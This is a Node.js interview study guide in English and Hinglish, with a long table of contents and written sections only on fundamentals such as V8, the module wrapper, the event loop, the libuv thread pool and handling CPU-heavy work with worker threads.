# Node.js Interview Question Collection
### Fundamentals
 
- [What is Node.js?](#what-is-nodejs)
- [What is Node.js runtime?](#what-is-nodejs-runtime)
- [What is difference between Node.js and JavaScript?](#what-is-difference-between-nodejs-and-javascript)
- [How does Node.js run JavaScript outside the browser?](#how-does-nodejs-run-javascript-outside-the-browser)
- [Node.js single-threaded?](#nodejs-single-threaded)
- [Node.js advantages and disadvantages?](#nodejs-advantages-and-disadvantages)
- [Node.js Applications?](#nodejs-applications)
- [What is V8 Engine](#what-is-v8-engine)
- [What is JIT compilation](#what-is-jit-compilation)
- [Stack Vs Heap Memory Management](#stack-vs-heap-memory-management)
- [Node.js CPU-intensive tasks ke liye suitable kyun nahi hai?](#nodejs-cpu-intensive-tasks-ke-liye-suitable-kyun-nahi-hai)
- [Node.js ka architecture kya hai?](#nodejs-ka-architecture-kya-hai)
### Node.js Modules
 
- [What is Built-in modules?](#what-is-built-in-modules)
- [User-defined / Local modules](#user-defined-local-modules)
- [node_modules](#node_modules)
- [What is npm?](#what-is-npm)
- [What is npx?](#what-is-npx)
- [What is package.json?](#what-is-packagejson)
- [What is package-lock.json?](#what-is-package-lockjson)
- [What is npm ci command?](#what-is-npm-ci-command)
- [What is npm scripts?](#what-is-npm-scripts)
- [What is Semantic Versioning?](#what-is-semantic-versioning)
- [What is Caret (^) Vs Tilde (~)](#what-is-caret-vs-tilde)
- [What is Dependencies vs devDependencies?](#what-is-dependencies-vs-devdependencies)
- [What is CommonJS?](#what-is-commonjs)
- [What is ES Modules?](#what-is-es-modules)
- [How require() works?](#how-require-works)
- [What is module.exports?](#what-is-moduleexports)
- [exports vs module.exports?](#exports-vs-moduleexports)
- [What is Node.js module caching?](#what-is-nodejs-module-caching)
- [What is Circular Dependency](#what-is-circular-dependency)
### http & Core Modules
 
- [HTTP kya hai?](#http-kya-hai)
- [What is HTTP request Object?](#what-is-http-request-object)
- [What is HTTP response Object?](#what-is-http-response-object)
- [fs module](#fs-module)
- [path module](#path-module)
- [url module](#url-module)
- [events - EventEmitter](#events---eventemitter)
- [os module](#os-module)
- [crypto module](#crypto-module)
- [stream module](#stream-module)
- [util module](#util-module)
- [buffer module (Binary Data)](#buffer-module-binary-data)
### Express.js
 
- [What is Express js](#what-is-express-js)
- [How to read Request body in express?](#how-to-read-request-body-in-express)
- [Route parameters?](#route-parameters)
- [Query parameters?](#query-parameters)
- [req.params vs req.query vs req.body](#reqparams-vs-reqquery-vs-reqbody)
- [GET vs POST?](#get-vs-post)
- [PUT vs PATCH?](#put-vs-patch)
- [DELETE request?](#delete-request)
- [What is Middleware?](#what-is-middleware)
- [Built-in middleware](#built-in-middleware)
- [Application-level middleware?](#application-level-middleware)
- [Middleware execution order?](#middleware-execution-order)
- [What is next() in Express?](#what-is-next-in-express)
- [Router-level middleware?](#router-level-middleware)
- [Error-handling middleware?](#error-handling-middleware)
- [What is express.urlencoded()](#what-is-expressurlencoded)
- [What is Controller?](#what-is-controller)
- [What is Router kya hota hai?](#what-is-router-kya-hota-hai)
### REST & Auth
 
- [What is REST API](#what-is-rest-api)
- [REST ke principles?](#rest-ke-principles)
- [Authentication & Authorization](#authentication-authorization)
- [What is JWT kya hai?](#what-is-jwt-kya-hai)
- [Access token vs Refresh token?](#access-token-vs-refresh-token)
- [Where to Store JWT Token?](#where-to-store-jwt-token)
- [What is HTTP-only cookie?](#what-is-http-only-cookie)
- [What is CORS kya hai?](#what-is-cors-kya-hai)
- [What is XSS?](#what-is-xss)
- [What is CSRF?](#what-is-csrf)
- [What is HTTP vs HTTPS?](#what-is-http-vs-https)
### Process, Errors & Security
 
- [What is Node.js process?](#what-is-nodejs-process)
- [What is Password hashing?](#what-is-password-hashing)
- [What is bcrypt?](#what-is-bcrypt)
- [What is Salt?](#what-is-salt)
- [What are types of Errors in Node.js?](#what-are-types-of-errors-in-nodejs)
- [Operational vs programmer errors?](#operational-vs-programmer-errors)
- [How do you handle errors in express](#how-do-you-handle-errors-in-express)
- [Global error handler?](#global-error-handler)
- [AppError class](#apperror-class)
- [asyncHandler.js](#asynchandlerjs)
- [Role-based authorization?](#role-based-authorization)
- [Permission-Based Authorization](#permission-based-authorization)
- [Unhandled Promise rejection?](#unhandled-promise-rejection)
- [uncaughtException vs unhandledRejection?](#uncaughtexception-vs-unhandledrejection)
- [What should you do when Process crashes?](#what-should-you-do-when-process-crashes)
- [What is Graceful shutdown?](#what-is-graceful-shutdown)
- [SIGTERM vs SIGINT](#sigterm-vs-sigint)
### Database & Node.js
 
- [How Node.js communicates with MongoDB?](#how-nodejs-communicates-with-mongodb)
- [CRUD in Node.js](#crud-in-nodejs)
- [What is Mongoose kya hai?](#what-is-mongoose-kya-hai)
- [What is Mongoose schema?](#what-is-mongoose-schema)
- [What is Model?](#what-is-model)
- [What is populate() in Mongoose?](#what-is-populate-in-mongoose)
- [What is MongoDB indexing?](#what-is-mongodb-indexing)
- [find() vs findOne()](#find-vs-findone)
- [findById()](#findbyid)
- [insertOne() vs insertMany() in MongoDB?](#insertone-vs-insertmany-in-mongodb)
- [What is Model.create() vs insertMany() in mongoose?](#what-is-modelcreate-vs-insertmany-in-mongoose)
- [Model.updateOne() vs Model.updateMany()](#modelupdateone-vs-modelupdatemany)
- [Model.findByIdAndUpdate() VS Model.findOneAndUpdate()](#modelfindbyidandupdate-vs-modelfindoneandupdate)
- [Model.deleteOne() VS Model.deleteMany()](#modeldeleteone-vs-modeldeletemany)
- [Model.findByIdAndDelete() VS Model.findOneAndDelete()](#modelfindbyidanddelete-vs-modelfindoneanddelete)
- [What is Projection?](#what-is-projection)
- [What is Aggregation in MongoDB](#what-is-aggregation-in-mongodb)
- [$lookup in mongodb](#lookup-in-mongodb)
- [What is Connection pooling?](#what-is-connection-pooling)
- [What does Database connection pool do?](#what-does-database-connection-pool-do)
- [What is Transaction?](#what-is-transaction)
- [What is Helmet?](#what-is-helmet)
- [What is sharding?](#what-is-sharding)
- [What is shard key?](#what-is-shard-key)
- [Replication](#replication)
- [What is Horizontal scaling?](#what-is-horizontal-scaling)
- [What is Vertical scaling?](#what-is-vertical-scaling)
- [What is Caching?](#what-is-caching)
- [Cache Hit vs Cache Miss](#cache-hit-vs-cache-miss)
- [What is Redis kya hai?](#what-is-redis-kya-hai)
- [What is Cache invalidation?](#what-is-cache-invalidation)
- [What is TTL?](#what-is-ttl)
- [Why do we use Redis in Node.js?](#why-do-we-use-redis-in-nodejs)
- [Load Balancer](#load-balancer)
- [Rate Limiting](#rate-limiting)
- [What is Nginx + Node.js architecture?](#what-is-nginx-nodejs-architecture)
- [What is Reverse Proxy?](#what-is-reverse-proxy)
- [Redis vs MongoDB?](#redis-vs-mongodb)
- [What is Session storage using Redis?](#what-is-session-storage-using-redis)
- [Distributed caching kya hai?](#distributed-caching-kya-hai)
- [Brute-force attack?](#brute-force-attack)
- [SQL Injection?](#sql-injection)
- [NoSQL Injection?](#nosql-injection)
- [TLS ka basic working?](#tls-ka-basic-working)
- [Secrets/environment variables safely kaise manage karoge?](#secretsenvironment-variables-safely-kaise-manage-karoge)
- [API security ke best practices?](#api-security-ke-best-practices)
### Advanced Node.js & Production
 
- [What are the Event Loop phases in Node.js?](#what-are-the-event-loop-phases-in-nodejs)
- [process.nextTick() vs setImmediate() vs setTimeout()?](#processnexttick-vs-setimmediate-vs-settimeout)
- [What is the libuv thread pool?](#what-is-the-libuv-thread-pool)
- [worker_threads vs child_process vs cluster?](#worker_threads-vs-child_process-vs-cluster)
- [What is the cluster module?](#what-is-the-cluster-module)
- [What is backpressure in streams, and what does pipe() do?](#what-is-backpressure-in-streams-and-what-does-pipe-do)
- [fs sync vs async (callback) vs promises?](#fs-sync-vs-async-callback-vs-promises)
- [What is util.promisify()?](#what-is-utilpromisify)
- [How do you use environment variables with dotenv?](#how-do-you-use-environment-variables-with-dotenv)
- [res.send() vs res.json() vs res.end()?](#ressend-vs-resjson-vs-resend)
- [Common HTTP status codes?](#common-http-status-codes)
- [What is an idempotent HTTP method?](#what-is-an-idempotent-http-method)
- [How do you implement pagination in a Node.js API?](#how-do-you-implement-pagination-in-a-nodejs-api)
- [How do you handle file uploads in Express (multer)?](#how-do-you-handle-file-uploads-in-express-multer)
- [Session-based auth vs JWT auth?](#session-based-auth-vs-jwt-auth)
- [What are Mongoose middleware (hooks)?](#what-are-mongoose-middleware-hooks)
- [What are Mongoose virtuals?](#what-are-mongoose-virtuals)
- [What does lean() do in Mongoose?](#what-does-lean-do-in-mongoose)
- [Embedding vs Referencing in MongoDB?](#embedding-vs-referencing-in-mongodb)
- [SQL vs NoSQL?](#sql-vs-nosql)
- [What are WebSockets / Socket.IO?](#what-are-websockets-socketio)
- [What are message queues (BullMQ / RabbitMQ) and why use them?](#what-are-message-queues-bullmq-rabbitmq-and-why-use-them)
- [How do you validate request data?](#how-do-you-validate-request-data)
- [How do you test a Node.js / Express API?](#how-do-you-test-a-nodejs-express-api)
- [How do you log in production?](#how-do-you-log-in-production)
- [How do you find a memory leak in Node.js?](#how-do-you-find-a-memory-leak-in-nodejs)
- [What is API versioning?](#what-is-api-versioning)
- [What is a microservices architecture?](#what-is-a-microservices-architecture)

- Node.js Basics
## Fundamentals

# What is Node.js?
Node.js is an open-source, cross-platform JavaScript runtime that allows you to run JavaScript outside of a web browser, typically on a server. It is built on Google's V8 JavaScript engine, the same engine used by Chrome.
```js

Node.js is a runtime that lets you run JavaScript outside the browser, for example on a server or on your own computer.

JavaScript used to run only inside browsers. In 2009, Ryan Dahl took V8, the JavaScript engine from Google Chrome, and added the things a server needs: access to files, networking and the operating system. The result was Node.js.

Browser JavaScript  = V8 engine + browser APIs (DOM, window, fetch, localStorage)
Node.js             = V8 engine + system APIs  (fs, http, path, process, os)

So it's the same language, but it runs somewhere else and has different tools available.


creates a basic web server:

const http= require("http");

const server = http.createServer((req,res)=>{
    res.writeHead(200,{
        'Content-Type':'text/plain'
    })
    res.end("Hello, Preeti!")
})
server.listen(3000,()=>{
    console.log(`Server is running on http://localhost:3000`)
})



Why it exists: non-blocking I/O

Older server models (like PHP with Apache) often used one thread per request. If a request waits on a database, that thread sits idle. With thousands of users, that adds up to thousands of mostly idle threads.

Node uses one main thread plus an event loop:

A request comes in, for example "read this file".
Node hands the slow work (disk, network, database) to the operating system or a background thread pool (libuv).
Node moves straight on to the next request instead of waiting.
When the slow work finishes, its callback goes into a queue, and the event loop runs it.

Think of a waiter who takes your order, gives it to the kitchen and serves other tables. They don't stand at the kitchen door waiting for your food.

const fs = require('fs');

console.log('1. Start');

fs.readFile('data.txt', 'utf8', (err, data) => {
  console.log('3. File contents:', data);   // runs later, when the file is ready
});

console.log('2. End');

Output: 1 → 2 → 3. The file read doesn't block the rest of the code.


A minimal web server
const http = require('http');

const server = http.createServer((req, res) => {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ message: 'Hello from Node!' }));
});

server.listen(3000, () => console.log('Running on http://localhost:3000'));

Run it with node server.js. That's a working API, with no Apache or IIS needed.


Piece	What it is
V8	Compiles and runs your JavaScript
libuv	A C library that provides the event loop and thread pool for async I/O
Core modules	Built-ins such as fs, http, path, os, events, stream, crypto
npm	The package manager, with the world's largest library registry
Modules	CommonJS (require) and ES Modules (import/export)
```
When you run this file with:

node app.js

and visit http://localhost:3000 in your browser, you'll see:

Hello, Preeti!


```js
#  Node mein top-level this {} kyun hota hai? 

1. Browser mein kya hota hai
Browser mein jab aap <script> mein code likhte ho, woh global scope mein chalta hai. Wahan top-level this = window.

// browser
console.log(this); // window

2. Node mein kya alag hai

Node aapki file ko directly nahi chalata. Chalane se pehle woh aapke poore code ko ek function ke andar wrap karta hai. Isko Module Wrapper Function kehte hain.

Maan lo aapne app.js mein likha:

console.log('Hello');
console.log(this);

Node use andar hi andar kuch aisa bana deta hai:

(function (exports, require, module, __filename, __dirname) {
  console.log('Hello');
  console.log(this);
});

Phir Node is function ko call karta hai, lekin this ko module.exports set karke:

wrapperFn.call(module.exports, module.exports, require, module, filename, dirname);
//              ↑ yeh "this" ban jaata hai

Shuru mein module.exports ek khaali object {} hota hai, isliye:

console.log(this);                    // {}
console.log(this === module.exports); // true
3. Proof
// app.js
module.exports.name = 'Vinay';
console.log(this); // { name: 'Vinay' }

this aur module.exports ek hi object hain, isliye ek mein change karoge to dusre mein bhi dikhega.

4. require aur __dirname bina import ke kaise mil jaate hain?

Yeh global variables nahi hain. Yeh us wrapper function ke parameters hain. Jaise:

function greet(name) {
  console.log(name); // name ko import nahi kiya, parameter se mila
}

Bilkul waise hi, har file ko yeh 5 cheezein parameter ki tarah milti hain:



Is wrapper ka fayda
Har file ka apna scope hota hai. Ek file mein var x = 5 likhoge to woh dusri file mein leak nahi hoga. Browser mein var global ban jaata, yahan nahi.
Private variables: jo cheez module.exports mein nahi daaloge, woh bahar se dikhegi hi nahi.
⚠️ Twist (interview mein bonus points)
Function ke andar this alag hai:
function f() { console.log(this); }
f(); // non-strict mein: global object; strict mode mein: undefined

Matlab {} sirf file ke top level pe milta hai.

ES Modules (import/export, .mjs files) mein top-level this = undefined. Wahan require aur __dirname bhi nahi milte, kyunki wahan yeh wrapper use nahi hota.


"Node runs every CommonJS file inside a module wrapper function and calls it with this set to module.exports. That's why top-level this is an empty object and not the global object. require, module, exports, __filename and __dirname look like globals, but they are actually parameters of that wrapper. The wrapper also gives each file its own private scope. In ES Modules, top-level this is undefined."
```

# What is Node.js runtime ?
Node.js is a JavaScript runtime environment built on Chrome's V8 JavaScript engine that provides the APIs and tools needed to execute JavaScript on the server.

```js
                    JavaScript Code
                                │
              ┌────────┴────────┐
              ↓                                  ↓
        Browser Runtime     Node.js Runtime
              │                                │
        V8 Engine                   V8 Engine
              │                                │
       DOM / window             Node APIs
       Web APIs                            fs, http
       localStorage                    path, events
              │                                 │
              ↓                                 ↓
        Web Application            Server / API
```
***What does Node.js actually provide?**

V8 alone can execute JavaScript, but a backend application needs more capabilities.

Node.js adds APIs such as:
```js
            Node.js Runtime
            │
            ├── V8 Engine
            │     └── Executes JavaScript
            │
            ├── Node APIs
            │     ├── fs       → File system
            │     ├── http     → HTTP server
            │     ├── path     → File paths
            │     ├── events   → Event system
            │     ├── crypto   → Cryptography
            │     └── stream   → Data streaming
            │
            ├── Event Loop
            │     └── Handles asynchronous operations
            │
            └── libuv
                └── Provides async I/O + event loop infrastructure
```



# What is difference between  Node.js and  JavaScript   ?
JavaScript is a programming language. Node.js is a runtime environment that lets JavaScript run outside the browser.
```js
"JavaScript is a programming language, defined by the ECMAScript specification. Node.js is a runtime environment that runs JavaScript outside the browser. It's built on Chrome's V8 engine plus libuv. The language is the same, but the environment is different. In the browser, JavaScript gets APIs like the DOM, window and localStorage. In Node it gets server-side APIs like fs, http, process and Buffer. So JavaScript is what you write, and Node.js is where and how it runs on a server."

javaScript is the language; Node.js is a runtime for that language.

// ✅ Works in BOTH: this is pure JavaScript (the language)
const nums = [1, 2, 3].map(n => n * 2);
const p = Promise.resolve(42);

// 🌐 Browser only
document.querySelector('h1');   // Node: ReferenceError: document is not defined
localStorage.setItem('a', 1);

// 🟢 Node only
const fs = require('fs');
fs.readFileSync('./file.txt');  // Browser: require is not defined
console.log(process.env.PORT);
console.log(__dirname);
```


# How does Node.js run JavaScript outside the browser?
Node.js uses Google's V8 JavaScript engine to execute JavaScript outside the browser. V8 handles JavaScript execution, while Node.js provides additional runtime APIs such as file system, networking, HTTP, timers, and OS access. Node.js also uses an event loop and asynchronous I/O to handle many operations efficiently.

Node.js uses the Google's V8 JavaScript engine to execute JavaScript. First, V8 parses the source code and creates an AST. The Ignition interpreter converts the code into bytecode and executes it. V8 collects runtime feedback, and frequently executed code can be optimized by the TurboFan compiler into optimized machine code. Node.js additionally provides APIs for filesystem, networking, timers and other system operations, along with the event loop for asynchronous operations.

```js
// app.js
const name = "Priti";

console.log(`Hello ${name}`);

                                    app.js
                                        │
                                        ▼
                                    Node.js
                                        │
                                        ▼
                                    V8 Engine
                                    │
                                    ├── Parse JavaScript   (Parsing is the process of analyzing JavaScript source code and  converting it into a structured representation, commonly an AST, so the JavaScript engine  can understand and execute it.)
                                    │
                                    ├── Compile
                                    │
                                    ├── Execute
                                    │
                                    ▼
                                    "Hello Priti"
```

```js
                 JavaScript
                     │
                     ▼
                ┌──────┐
                │ Parser  │
                └──┬───┘
                      │
                      ▼
                    AST
                      │
                      ▼
              ┌─────────┐
              │   Ignition      
              │ Interpreter      
              └ ──┬──────┘
                     │
                     ▼
                  Bytecode
                     │
                     ▼
                  Execute
                     │
                     ▼
              Type Feedback
                     │
                     ▼
              ┌─────────┐
              │   TurboFan         
              │   Compiler         
              └── ┬──────┘
                     │
                     ▼
            Optimized Machine Code
                     │
                     ▼
                    CPU
```

```js
                                                        JavaScript Code
                                                                    │
                                                                    ▼
                                                        ┌──────────┐
                                                        │ Call Stack         
                                                        └─────┬────┘
                                                                    │
                                                    Async operation?
                                                        ┌─────┴─────┐
                                                        YES                NO
                                                        │                     │
                                                        ▼                     ▼
                                                Node.js APIs          Execute
                                                        │
                                            ┌─────┼──────┐
                                            ▼          ▼            ▼
                                        Timer       I/O      Network
                                            │         │             │
                                            └─────────┼──┘
                                                        ▼
                                                Callback Ready
                                                        │
                                                        ▼
                                                    Event Loop
                                                        │
                                                        ▼
                                                Microtasks / Queues
                                                        │
                                                        ▼
                                                    Call Stack
                                                        │
                                                        ▼
                                                    Execute
```

# Node.js single-threaded ?
"Node.js runs JavaScript on a single main thread, but the process itself is not single-threaded. Network I/O is handled by the operating system, while file system and some crypto work goes to libuv's thread pool, which has 4 threads by default. The event loop runs the callbacks when the work is done. This makes Node great for I/O-heavy apps, but CPU-heavy code blocks the main thread, so I would use worker threads for that."



libuv	A C library that provides the event loop and thread pool, and talks to the OS


Thread pool (4 threads by default)	Does blocking work in the background: async fs calls, dns.lookup, crypto.pbkdf2, zlib

```js


The event loop is not a separate thread. It runs on the main thread, which is why heavy JS code blocks it.

Example 1: reading a file


fs.readFile('data.txt', 'utf8', (err, data) => console.log(data));
console.log('Next line');


V8 runs fs.readFile on the main thread.
Node's fs API passes the job to libuv.
A thread pool thread reads the file.
Meanwhile, the main thread prints Next line.
When the read finishes, libuv queues the callback.
The event loop runs the callback, and V8 prints the data.



Example 2: calling an API
https.get('https://example.com', (res) => console.log(res.statusCode));

The OS waits for the network response, so no thread sits blocked on it. The one exception is looking up the domain name (dns.lookup), which uses the thread pool.

🗣️ How to say it in an interview

"V8 executes the JavaScript on the main thread. When there is async work, Node hands it to libuv. Libuv uses the operating system for network I/O and its thread pool for things like file system and crypto work. When the work completes, the event loop runs the callback on the main thread."


Who does the work in each case: main thread, thread pool or OS?

fs.readFile('a.txt', cb)
for (let i = 0; i < 1e9; i++) {}
Waiting for an incoming HTTP request
crypto.pbkdf2(...) with a callback
fs.readFileSync('a.txt')


Three things to fix

1. The event loop does not read the file. A thread pool thread does. The event loop only runs your callback after the read is finished.

2. Crypto is not network I/O. pbkdf2 is pure CPU calculation, so there is nothing for the OS to wait on. Libuv runs it on a pool thread to keep the main thread free.

3. The call stack does not do work. It only tracks which function is running. V8 executes the code on the main thread.


"The for loop is synchronous, so V8 runs it on the main thread. fs.readFile is asynchronous, so libuv gives it to a thread pool thread, and the event loop runs the callback when it finishes. crypto.pbkdf2 also uses the thread pool because it is CPU-heavy. Waiting for HTTP requests is handled by the operating system. readFileSync runs on the main thread and blocks it until the file is read."



The thread pool

The thread pool is a group of pre-created threads (4 by default, configurable up to 1024 with UV_THREADPOOL_SIZE). It handles work that would otherwise block the main thread and that the OS cannot do asynchronously:


he operating system kernel

Network I/O does not use the thread pool. Modern operating systems can watch thousands of sockets at once and report when one has data. libuv registers each socket with the OS (epoll, kqueue or IOCP) and goes back to the loop. No thread waits on a socket.


const http = require('http');

http.createServer((req, res) => {
  // Every incoming connection is a socket watched by the OS.
  // 10,000 idle connections do not need 10,000 threads.
  res.end('hello');
}).listen(3000);


// libuv → coordinate asynchronous operations 

                                        Node.js
                                           │
             ┌──────────────┴──────────────┐
             │                                                          │
             ▼                                                          ▼
            V8                                                       libuv
             │                                                         │
             ▼                                           ┌──────┴────────┐
     JavaScript Execution                       │                              │
             │                                            ▼                              ▼
             ▼                                    Event Loop               Worker Pool
        Call Stack                                      │                           │
             │                                              │               ┌─────┼─────┐
            ▼                                                              W1        W2      W3 ▼                                             
             │                                              │
             └───────────────────────┴───────────┐
                                                                                     │
                                                                                     ▼
                                                                                Call Stack

```

```js
Node.js mein aapka JavaScript code ek hi thread pe chalta hai (main thread / event loop). Lekin Node.js poora single-threaded nahi hai. Background mein kaafi threads kaam karte hain.


1. Kya single-threaded hai?

JavaScript execution. Matlab ek time pe sirf ek hi line of JS chal sakti hai, ek hi call stack hai.

console.log('A');
while (true) {}      // main thread block ho gaya
console.log('B');    // kabhi nahi chalega

Agar yeh server pe ho, to saare users ke requests ruk jaayenge, kyunki JS chalane wala thread ek hi hai.

2. To phir hazaaron requests ek saath kaise handle hoti hain?

Kyunki slow kaam (I/O) main thread khud nahi karta. Woh kaam delegate kar deta hai.



Network I/O thread pool use nahi karta. OS khud async network sambhal leta hai. Thread pool sirf file system, crypto, zlib aur dns.lookup ke liye hai.


const crypto = require('crypto');
const start = Date.now();

for (let i = 1; i <= 6; i++) {
  crypto.pbkdf2('pass', 'salt', 100000, 64, 'sha512', () => {
    console.log(`Task ${i}: ${Date.now() - start}ms`);
  });
}


Task 1: 500ms
Task 2: 505ms
Task 3: 510ms
Task 4: 512ms   ← pehle 4 saath mein khatam (4 threads)
Task 5: 1010ms
Task 6: 1015ms  ← baaki 2 ko wait karna pada
Agar Node poora single-threaded hota, to har task ek ke baad ek chalta: 500, 1000, 1500, ...

Thread pool ka size badha sakte ho:

$env:UV_THREADPOOL_SIZE=8; node app.js





"libuv is the C library under Node that provides the event loop and a thread pool. The thread pool has 4 threads by default, configurable with UV_THREADPOOL_SIZE. It handles operations the OS can't do asynchronously, or that are CPU-intensive: file system calls, crypto functions like pbkdf2 and scrypt, zlib compression and dns.lookup. Network I/O doesn't use the thread pool, because the OS handles it asynchronously through epoll, kqueue or IOCP. When a pool task finishes, its callback is queued and the event loop runs it on the main thread."


1. libuv kya hai?

libuv ek C library hai jo Node.js ke andar hoti hai. Node ke do main hisse hain:

Node.js = V8 (JS chalata hai) + libuv (async kaam sambhalta hai)

libuv ke 2 bade kaam:

Event Loop chalana
Thread Pool dena, un kaamo ke liye jo OS async tareeke se nahi kar sakta
2. Thread Pool kya hota hai?

Pehle se bane hue threads ka group jo ready baithe rehte hain. Kaam aaya, ek free thread ne utha liya, kaam karke wapas pool mein aa gaya.

Example: ek call center socho jisme 4 employees hain.

Call aayi, koi free employee utha leta hai
Charon busy hain, to 5th call queue mein wait karegi
Jo pehle free hoga, woh agli call lega

Har kaam ke liye naya thread banana aur phir destroy karna mehenga padta hai, isliye pehle se bane threads reuse kiye jaate hain.

Default size: 4 threads. Maximum 1024 tak badha sakte ho (UV_THREADPOOL_SIZE).

3. Thread Pool ki zarurat kyun padi?

OS kuch kaam khud async kar leta hai, jaise network (sockets). Lekin kuch kaam OS ke paas async version mein nahi hote, ya CPU-heavy hote hain. Agar unhe main thread pe chalate to woh block ho jaata. Isliye libuv unhe thread pool mein bhej deta hai.



Helper: time()
const start = Date.now();
const time = () => `${String(Date.now() - start).padStart(5)} ms`;

Program start hone ke baad kitne milliseconds hue, woh batata hai. Isse dikhega ki kaunsa kaam kab khatam hua.

Helper: hash(): thread pool ko kaam dena
function hash(label) {
  crypto.pbkdf2('password', 'salt', 300000, 64, 'sha512', () => {
    console.log(`${time()}  ✅ ${label} done`);
  });
}
crypto.pbkdf2 password ko 3 lakh baar hash karta hai, jo CPU ka bhaari kaam hai
Yeh async version hai, to Node isse libuv thread pool mein bhejta hai
Main thread turant aage badh jaata hai
Kaam khatam hone pe callback main thread pe chalta hai aur time print karta hai
```



# Node.js  advantages and disadvantages?

**Advantages**

⚡ Asynchronous and Non-blocking I/O
🔄 Event-driven
🔁 Event Loop
🧵 Single main JS thread
🚀 V8 Engine
📦 npm Ecosystem
🌍 Cross-platform
🌐 HTTP & Networking
📁 File System
📈 I/O Scalability
🔌 Real-time support
🛠️ Built-in modules

**Disadvantages**

🐢 Not ideal for CPU-intensive work on the main thread — heavy computation blocks the event loop (use worker_threads / child processes / separate services)
🌀 Callback / async complexity — needs disciplined error handling (Promises, async/await)
🧵 One crash can take down the whole process — needs process managers (PM2) and graceful error handling
📦 npm ecosystem quality varies — dependency and supply-chain risk
🔧 Less built-in structure than "batteries-included" frameworks — architecture decisions are left to you


# Node.js    Applications ?
Node.js is a good choice for I/O-intensive and highly concurrent applications such as REST APIs, real-time applications, streaming services, microservices, and notification systems. Its non-blocking, event-driven architecture allows it to handle many I/O operations efficiently. It is less suitable for CPU-intensive work when that work runs on the main JavaScript thread and blocks the event loop.

1. 🌐 REST APIs / Backend APIs
2. 💬 Real-Time Applications:
                                Chat application
                                Live notifications
                                Multiplayer features
                                Collaborative applications
                                Live dashboards
3. 📺 Streaming Applications:
                                Video/audio streaming
                                Large file downloads
                                Data streaming
4. 📊 I/O-Heavy Applications:
                                Database
                                File System
                                Network
                                External API
                                Cache
5. 🧩 Microservices
6. 🔔 Notification Systems
                                Email notification service
                                Push notifications
                                Live alerts
                                Activity notifications
7. 🖥️ Server-Side Web Applications

# Node.js CPU-intensive tasks ke liye suitable kyun nahi hai?

Because JavaScript runs on a single main thread. A long CPU-bound task (image processing, big JSON parsing, crypto loops, heavy calculations) keeps the call stack busy, so the event loop cannot pick up other requests — every other user waits. Solutions: `worker_threads`, `child_process`, a job queue (BullMQ + Redis) or a separate service.
```js

Node mein saara JavaScript sirf main thread pe chalta hai. CPU-heavy kaam (bada loop, image processing, bada JSON.parse, ML calculation) main thread ko pakad leta hai. Jab tak woh khatam nahi hota, event loop ruka rehta hai, aur koi aur request, timer ya callback nahi chal sakta.
const http = require('http');

http.createServer((req, res) => {
  if (req.url === '/heavy') {
    // CPU-heavy: ~5 second ka calculation
    let sum = 0;
    for (let i = 0; i < 5e9; i++) sum += i;
    return res.end(`Sum: ${sum}`);
  }

  if (req.url === '/fast') {
    return res.end('Fast response!');   // turant aana chahiye
  }
}).listen(3000);

0 s    User A → /heavy   → main thread loop mein phans gaya 🔒
1 s    User B → /fast    → WAIT... (sirf ek line ka kaam, phir bhi atka)
2 s    User C → /fast    → WAIT...
5 s    loop khatam → A ko jawab → ab jaake B aur C ko jawab
User B ka kaam 1 millisecond ka tha, phir bhi use 4 second wait karna pada. Ek user ne poora server freeze kar diya. Isi ko “blocking the event loop” kehte hain.


"Thread pool to hai, woh kyun nahi bachata?"


Thread pool sirf Node ke built-in native kaamon ke liye hai: fs, crypto.pbkdf2, zlib, dns.lookup.
Aapka khud ka likha JavaScript (jaise upar wala for loop) thread pool mein kabhi nahi jaata. Woh hamesha main thread pe chalta hai.


crypto.pbkdf2(...)          → thread pool ✅ (Node ka C++ code)
for (i < 5e9) { sum += i }  → main thread ❌ (aapka JS code)



Solutions: Node mein bhi CPU kaam kar sakte ho

Solution 1: worker_threads (sabse common answer)
Heavy kaam ko alag thread pe bhejo, taaki main thread free rahe.

// main.js
const http = require('http');
const { Worker } = require('worker_threads');

http.createServer((req, res) => {
  if (req.url === '/heavy') {
    const worker = new Worker('./heavy-worker.js', { workerData: 5e9 });
    worker.on('message', (sum) => res.end(`Sum: ${sum}`));
    worker.on('error', (err) => res.end(`Error: ${err.message}`));
    return;
  }
  if (req.url === '/fast') return res.end('Fast response!'); // ✅ ab turant
}).listen(3000);
// heavy-worker.js: yeh alag thread pe chalta hai
const { parentPort, workerData } = require('worker_threads');

let sum = 0;
for (let i = 0; i < workerData; i++) sum += i;
parentPort.postMessage(sum);   // result main thread ko bhejo

Ab /heavy worker thread pe chalega aur /fast turant jawab dega. ✅
(Production mein har request pe naya Worker banane ki jagah worker pool use karte hain, jaise piscina library.)

Solution 2: cluster / PM2
Har CPU core pe alag Node process chalao. Ek process atka to baaki requests sambhal lenge.

pm2 start app.js -i max

⚠️ Yeh load baantta hai, problem khatam nahi karta. Jis process pe heavy kaam chal raha hai, uske users phir bhi atkenge.

Solution 3: child_process
Alag program chalao, jaise image ke liye ffmpeg, ya ek Python script.

Solution 4: Job queue (badi apps ke liye)
Kaam ko queue mein daalo (BullMQ + Redis), alag worker service use process kare, aur user ko baad mein result do. Jaise YouTube pe video upload: "Processing..." dikhta hai.

Solution 5: Kaam ko tukdon mein todna

function heavyInChunks(i = 0, sum = 0) {
  const end = Math.min(i + 1e6, 5e9);
  for (; i < end; i++) sum += i;
  if (i < 5e9) setImmediate(() => heavyInChunks(i, sum)); // beech mein event loop ko saans lene do
  else console.log(sum);
}

Har chunk ke baad event loop dusri requests sambhal leta hai. Kaam dheere hota hai, par server freeze nahi hota.


"Node runs all JavaScript on a single main thread with an event loop. That's great for I/O-bound work, because I/O is handed off to the OS or libuv's thread pool and the main thread stays free. But CPU-bound work, like heavy loops, image processing or large JSON parsing, runs on the main thread itself and blocks the event loop. While it runs, no other request can be served, so one heavy request slows down every user. The thread pool doesn't help, because it only runs Node's native operations like fs and crypto, not your own JavaScript.

That doesn't mean Node can't do CPU work at all. We can move it to worker_threads, scale across cores with cluster or PM2, use child processes, or push it to a job queue like BullMQ. But if the app is mostly CPU-heavy, a language with real multithreading like Go, Java or Rust is usually a better fit."

 "I/O mein Node delegate karta hai, CPU mein Node khud phans jaata hai." 🎯
```

# Node.js ka architecture kya hai?

Node.js uses a **single-threaded, event-driven, non-blocking I/O** architecture:
- **V8** executes JavaScript (call stack + heap).
- **libuv** provides the event loop and a thread pool (default 4 threads) for work like file system, DNS, crypto and compression.
